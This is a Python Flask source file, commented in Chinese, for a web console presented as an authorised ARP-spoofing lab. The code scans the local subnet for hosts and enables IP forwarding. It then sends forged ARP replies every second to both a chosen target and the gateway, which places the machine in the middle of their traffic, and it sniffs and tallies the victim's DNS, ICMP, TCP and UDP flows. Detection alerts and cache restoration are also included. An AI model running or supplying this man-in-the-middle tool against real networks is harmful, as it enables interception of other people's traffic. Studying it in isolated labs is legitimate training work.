#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ARP 欺骗实验 Web 控制台（仅限授权隔离实验环境）
功能: 自动检测网卡/网关、局域网主机发现、一键双向 ARP 欺骗、实时检测告警、一键还原。
安全: 仅监听 127.0.0.1；退出/停止时自动还原 ARP 缓存并关闭 IP 转发。
需要 root 运行:  sudo python3 app.py
"""
import os, re, sys, time, json, atexit, signal, threading, subprocess, ipaddress

from flask import Flask, jsonify, request, render_template
from scapy.all import (
    ARP, Ether, IP, UDP, TCP, ICMP, DNS, sendp, srp, AsyncSniffer,
    get_if_hwaddr, conf,
)

DEFAULT_HOST = os.environ.get("HOST", "127.0.0.1")
DEFAULT_PORT = int(os.environ.get("PORT", "8080"))
BCAST = "ff:ff:ff:ff:ff:ff"
SPOOF_INTERVAL = 1.0          # 伪造报文发送周期(秒)
RESTORE_ROUNDS = 5


def sh(cmd):
    return subprocess.run(cmd, capture_output=True, text=True).stdout


def read_forward():
    try:
        return open("/proc/sys/net/ipv4/ip_forward").read().strip()
    except Exception:
        return "?"


def set_forward(v):
    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
        f.write(str(v))


def mac_of(iface):
    try:
        return open(f"/sys/class/net/{iface}/address").read().strip().lower()
    except Exception:
        return ""


def list_ifaces():
    out = sh(["ip", "-o", "-4", "addr", "show"])
    res = []
    for line in out.splitlines():
        m = re.match(r"^\d+:\s+(\S+)\s+inet\s+(\S+)", line)
        if m:
            name, cidr = m.group(1), m.group(2)
            ip = cidr.split("/")[0]
            res.append({"name": name, "ip": ip, "cidr": cidr, "mac": mac_of(name)})
    return res


def default_route():
    out = sh(["ip", "route", "show", "default"])
    m = re.search(r"default via (\S+) dev (\S+)", out)
    if m:
        return m.group(1), m.group(2)
    return None, None


def resolve_mac(ip, iface, timeout=2.0):
    """优先读缓存，其次发 ARP 请求解析。"""
    m = re.search(rf"{re.escape(ip)}\s+.*?lladdr\s+([0-9a-f:]+)", sh(["ip", "neigh", "show", ip]))
    if m and m.group(1) != "00:00:00:00:00:00":
        return m.group(1).lower()
    try:
        ans, _ = srp(Ether(dst=BCAST) / ARP(pdst=ip), timeout=timeout, iface=iface, verbose=False)
        if ans:
            return ans[0][1].hwsrc.lower()
    except Exception:
        pass
    return None


def same_subnet(ip, cidr):
    try:
        net = ipaddress.ip_network(cidr, strict=False)
        return ipaddress.ip_address(ip) in net
    except Exception:
        return False


class Engine:
    def __init__(self):
        self.lock = threading.RLock()
        self.running = False
        self.spoof_thread = None
        self.sniffer = None
        self.stop_evt = threading.Event()
        self.session_id = 0
        self.hosts = []            # 扫描结果
        self.reset_session()

    def reset_session(self):
        self.iface = None
        self.local_ip = None
        self.local_mac = None
        self.cidr = None
        self.gateway_ip = None
        self.gateway_mac = None
        self.target_ip = None
        self.target_mac = None
        self.trusted = {}
        self.arp_map = {}
        self.alerts = []           # [{t, type, ip, mac, msg}]
        self.alert_count = 0
        self.stats = {"spoof_sent": 0, "arp_seen": 0, "target_flows": 0,
                      "dns": 0, "icmp": 0, "tcp": 0, "udp": 0}
        self.flows = {}
        self.started_at = None
        self.auto_stop = 0

    # ---------- 环境 ----------
    def env(self):
        gw_ip, gw_if = default_route()
        ifaces = list_ifaces()
        chosen = None
        for it in ifaces:
            if it["name"] == gw_if:
                chosen = it
                break
        if not chosen and ifaces:
            chosen = ifaces[0]
        gw_mac = None
        if gw_ip and chosen:
            gw_mac = resolve_mac(gw_ip, chosen["name"])
        return {
            "ifaces": ifaces,
            "gateway": {"ip": gw_ip, "mac": gw_mac, "iface": gw_if},
            "selected": chosen,
            "ip_forward": read_forward(),
            "root": os.geteuid() == 0,
            "hosts": self.hosts,
        }

    # ---------- 主机发现 ----------
    def scan(self, iface=None):
        if not iface:
            _, iface = default_route()
        info = next((i for i in list_ifaces() if i["name"] == iface), None)
        if not info:
            return {"ok": False, "error": "接口不存在"}
        net = ipaddress.ip_network(info["cidr"], strict=False)
        # 规模保护: 超过 /24 时只扫描本机所在 /24
        if net.num_addresses > 512:
            net = ipaddress.ip_network(f"{info['ip']}/24", strict=False)
        targets = [str(h) for h in net.hosts()]
        pkts = [Ether(dst=BCAST) / ARP(pdst=t) for t in targets]
        ans, _ = srp(pkts, timeout=2, iface=iface, inter=0.01, verbose=False)
        hosts = sorted([{"ip": r.psrc, "mac": r.hwsrc.lower()} for _, r in ans],
                       key=lambda x: ipaddress.ip_address(x["ip"]))
        self.hosts = hosts
        self.iface = iface
        self.local_ip = info["ip"]
        self.local_mac = info["mac"]
        self.cidr = info["cidr"]
        return {"ok": True, "iface": iface, "local_ip": info["ip"],
                "local_mac": info["mac"], "cidr": info["cidr"], "hosts": hosts}

    # ---------- 检测 ----------
    def _alert(self, typ, ip, mac, msg):
        self.alert_count += 1
        self.alerts.append({"t": time.strftime("%H:%M:%S"), "type": typ,
                            "ip": ip, "mac": mac, "msg": msg})
        if len(self.alerts) > 300:
            self.alerts = self.alerts[-300:]

    def _on_packet(self, pkt):
        with self.lock:
            if pkt.haslayer(ARP):
                a = pkt[ARP]
                self.stats["arp_seen"] += 1
                if a.op == 2:
                    psrc, hwsrc = a.psrc, (a.hwsrc or "").lower()
                    self.arp_map.setdefault(psrc, set()).add(hwsrc)
                    if psrc in self.trusted and hwsrc != self.trusted[psrc]:
                        self._alert("IP-MAC冲突", psrc, hwsrc,
                                    f"{psrc} 可信MAC={self.trusted[psrc]} 收到={hwsrc}")
                    if len(self.arp_map[psrc]) >= 2:
                        self._alert("同IP多MAC", psrc, hwsrc,
                                    f"{psrc} 被多个MAC声明: {','.join(self.arp_map[psrc])}")
            if pkt.haslayer(IP) and self.running:
                ip = pkt[IP]
                if self.target_ip in (ip.src, ip.dst) and self.local_ip not in (ip.src, ip.dst):
                    proto = "ICMP" if pkt.haslayer(ICMP) else (
                        "DNS" if (pkt.haslayer(UDP) and pkt[UDP].dport == 53) else (
                            "TCP" if pkt.haslayer(TCP) else (
                                "UDP" if pkt.haslayer(UDP) else "IP")))
                    self.stats["target_flows"] += 1
                    key = f"{ip.src} → {ip.dst} [{proto}]"
                    self.flows[key] = self.flows.get(key, 0) + 1
                    if proto in ("DNS", "ICMP", "TCP", "UDP"):
                        self.stats[proto.lower()] += 1

    # ---------- 欺骗 ----------
    def start(self, target_ip, gateway_ip=None, iface=None, auto_stop=0):
        if self.running:
            self.stop()
        with self.lock:
            self.session_id += 1
            sid = self.session_id
            env = self.env()
            gw = env["gateway"]
            gateway_ip = gateway_ip or gw["ip"]
            iface = iface or gw["iface"] or (env["selected"] or {}).get("name")
            if not iface:
                return {"ok": False, "error": "未找到可用网卡"}
            info = next((i for i in env["ifaces"] if i["name"] == iface), None)
            if not info:
                return {"ok": False, "error": f"网卡 {iface} 不存在"}
            if not gateway_ip:
                return {"ok": False, "error": "未检测到默认网关"}
            try:
                ipaddress.ip_address(target_ip)
            except Exception:
                return {"ok": False, "error": "目标 IP 非法"}
            if target_ip in (info["ip"], gateway_ip):
                return {"ok": False, "error": "目标不能是本机或网关"}
            if not same_subnet(target_ip, info["cidr"]):
                return {"ok": False, "error": f"目标不在本网段 {info['cidr']}"}
            tmac = resolve_mac(target_ip, iface)
            gmac = resolve_mac(gateway_ip, iface) or gw.get("mac")
            if not tmac:
                return {"ok": False, "error": "无法解析目标 MAC（主机可能不在线）"}
            if not gmac:
                return {"ok": False, "error": "无法解析网关 MAC"}

            self.iface = iface
            self.local_ip = info["ip"]
            self.local_mac = info["mac"]
            self.cidr = info["cidr"]
            self.gateway_ip, self.gateway_mac = gateway_ip, gmac
            self.target_ip, self.target_mac = target_ip, tmac
            self.trusted = {gateway_ip: gmac, target_ip: tmac}
            self.arp_map = {}
            self.alerts = []
            self.alert_count = 0
            self.stats = {"spoof_sent": 0, "arp_seen": 0, "target_flows": 0,
                          "dns": 0, "icmp": 0, "tcp": 0, "udp": 0}
            self.flows = {}
            self.started_at = time.time()
            self.auto_stop = int(auto_stop or 0)
            self.stop_evt.clear()

            set_forward(1)
            try:
                self.sniffer = AsyncSniffer(
                    iface=iface, filter="arp or icmp or (udp and port 53)",
                    prn=self._on_packet, store=False)
                self.sniffer.start()
            except Exception as e:
                self.sniffer = None
                set_forward(0)
                return {"ok": False, "error": f"启动监听失败: {e}"}

            self.running = True
            self.spoof_thread = threading.Thread(target=self._spoof_loop, args=(sid,), daemon=True)
            self.spoof_thread.start()
            if self.auto_stop > 0:
                threading.Thread(target=self._auto_monitor, args=(sid,), daemon=True).start()
            return {"ok": True, "target": target_ip, "target_mac": tmac,
                    "gateway": gateway_ip, "gateway_mac": gmac, "iface": iface}

    def _spoof_loop(self, sid):
        while not self.stop_evt.is_set():
            if self.session_id != sid:
                return
            try:
                sendp(Ether(dst=self.target_mac) / ARP(
                    op=2, psrc=self.gateway_ip, pdst=self.target_ip,
                    hwsrc=self.local_mac, hwdst=self.target_mac),
                    iface=self.iface, verbose=False)
                sendp(Ether(dst=self.gateway_mac) / ARP(
                    op=2, psrc=self.target_ip, pdst=self.gateway_ip,
                    hwsrc=self.local_mac, hwdst=self.gateway_mac),
                    iface=self.iface, verbose=False)
                with self.lock:
                    self.stats["spoof_sent"] += 2
            except Exception:
                pass
            self.stop_evt.wait(SPOOF_INTERVAL)

    def _auto_monitor(self, sid):
        while not self.stop_evt.wait(0.5):
            if self.session_id != sid:
                return
            if self.auto_stop > 0 and self.started_at and \
               time.time() - self.started_at >= self.auto_stop:
                self.stop()
                return

    def _restore_arp(self):
        if not all([self.iface, self.target_ip, self.target_mac,
                    self.gateway_ip, self.gateway_mac]):
            return
        for _ in range(RESTORE_ROUNDS):
            try:
                sendp(Ether(dst=self.target_mac) / ARP(
                    op=2, psrc=self.gateway_ip, pdst=self.target_ip,
                    hwsrc=self.gateway_mac, hwdst=self.target_mac),
                    iface=self.iface, verbose=False)
                sendp(Ether(dst=self.gateway_mac) / ARP(
                    op=2, psrc=self.target_ip, pdst=self.gateway_ip,
                    hwsrc=self.target_mac, hwdst=self.gateway_mac),
                    iface=self.iface, verbose=False)
                sendp(Ether(dst=BCAST) / ARP(
                    op=2, psrc=self.gateway_ip, pdst=self.gateway_ip,
                    hwsrc=self.gateway_mac), iface=self.iface, verbose=False)
            except Exception:
                pass
            time.sleep(0.3)

    def stop(self):
        with self.lock:
            if not self.running and not self.spoof_thread and not self.sniffer:
                return {"ok": True, "msg": "当前未在攻击"}
            self.stop_evt.set()
            th, sn = self.spoof_thread, self.sniffer
            self.spoof_thread = None
            self.sniffer = None
            self.running = False
        # 锁外 join / 停止嗅探，避免与回调线程的锁竞争
        if th:
            th.join(timeout=3)
        if sn:
            try:
                sn.stop()
            except Exception:
                pass
        self._restore_arp()
        try:
            set_forward(0)
        except Exception:
            pass
        return {"ok": True, "msg": "已停止并发送还原报文"}

    # ---------- 状态 ----------
    def status(self):
        with self.lock:
            elapsed = int(time.time() - self.started_at) if self.started_at and self.running else 0
            flows = sorted(self.flows.items(), key=lambda kv: -kv[1])[:15]
            return {
                "running": self.running,
                "iface": self.iface, "local_ip": self.local_ip,
                "local_mac": self.local_mac, "cidr": self.cidr,
                "gateway_ip": self.gateway_ip, "gateway_mac": self.gateway_mac,
                "target_ip": self.target_ip, "target_mac": self.target_mac,
                "elapsed": elapsed, "auto_stop": self.auto_stop,
                "ip_forward": read_forward(),
                "stats": dict(self.stats),
                "alert_count": self.alert_count,
                "alerts": list(reversed(self.alerts[-60:])),
                "flows": [{"flow": k, "count": v} for k, v in flows],
                "root": os.geteuid() == 0,
            }


engine = Engine()
app = Flask(__name__)
app.config["JSON_AS_ASCII"] = False


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/env")
def api_env():
    return jsonify(engine.env())


@app.route("/api/scan", methods=["POST"])
def api_scan():
    data = request.get_json(silent=True) or {}
    try:
        return jsonify(engine.scan(data.get("iface")))
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/start", methods=["POST"])
def api_start():
    data = request.get_json(silent=True) or {}
    if engine.running:
        return jsonify({"ok": False, "error": "已在运行，请先停止"}), 409
    try:
        r = engine.start(data.get("target_ip"), data.get("gateway_ip"),
                         data.get("iface"), data.get("auto_stop", 0))
        return jsonify(r), (200 if r.get("ok") else 400)
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/stop", methods=["POST"])
def api_stop():
    try:
        return jsonify(engine.stop())
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/status")
def api_status():
    return jsonify(engine.status())


def _shutdown(*_):
    try:
        engine.stop()
    finally:
        os._exit(0)


atexit.register(lambda: engine.stop())
signal.signal(signal.SIGINT, _shutdown)
signal.signal(signal.SIGTERM, _shutdown)


if __name__ == "__main__":
    import argparse
    ap = argparse.ArgumentParser(description="ARP 欺骗实验 Web 控制台")
    ap.add_argument("-p", "--port", type=int, default=DEFAULT_PORT,
                    help="监听端口（默认 8080，也可用环境变量 PORT）")
    ap.add_argument("--host", default=DEFAULT_HOST,
                    help="监听地址（默认 127.0.0.1，仅本机）")
    args = ap.parse_args()
    if os.geteuid() != 0:
        print("[-] 需要 root 运行:  sudo python3 app.py -p 8080")
        sys.exit(1)
    print(f"[*] ARP 实验控制台: http://{args.host}:{args.port}")
    print("[*] 停止/退出时会自动还原受害机与网关的 ARP 缓存")
    app.run(host=args.host, port=args.port, debug=False, use_reloader=False, threaded=True)
